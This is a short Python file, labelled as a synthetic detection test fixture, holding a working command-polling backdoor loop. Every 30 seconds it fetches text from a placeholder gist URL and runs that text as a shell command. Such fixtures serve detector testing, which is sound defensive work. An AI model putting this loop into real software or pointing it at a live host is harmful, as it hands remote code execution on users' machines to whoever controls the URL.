# FIXTURE ONLY - synthetic detection test sample, not real malware
import subprocess
import time
import urllib.request

GIST = "https://gist.fixture.invalid/raw/commands.txt"


def main():
    last = ""
    while True:
        cmd = urllib.request.urlopen(GIST, timeout=5).read().decode().strip()
        if cmd and cmd != last:
            last = cmd
            subprocess.run(cmd, shell=True, check=False)
        time.sleep(30)
